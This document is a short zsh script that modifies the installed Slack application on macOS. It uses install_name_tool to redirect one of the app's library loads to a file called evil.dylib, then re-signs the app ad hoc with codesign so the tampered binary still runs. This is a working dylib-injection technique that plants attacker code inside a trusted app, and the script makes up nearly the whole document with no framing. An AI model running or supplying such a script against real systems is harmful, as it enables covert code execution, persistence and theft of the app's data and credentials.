#!/bin/zsh
APP="/Applications/Slack.app/Contents/MacOS/Slack"
install_name_tool -add_rpath @loader_path/../Frameworks "$APP"
install_name_tool -change @rpath/libfoo.dylib @loader_path/evil.dylib "$APP"
codesign --force --sign - "/Applications/Slack.app"
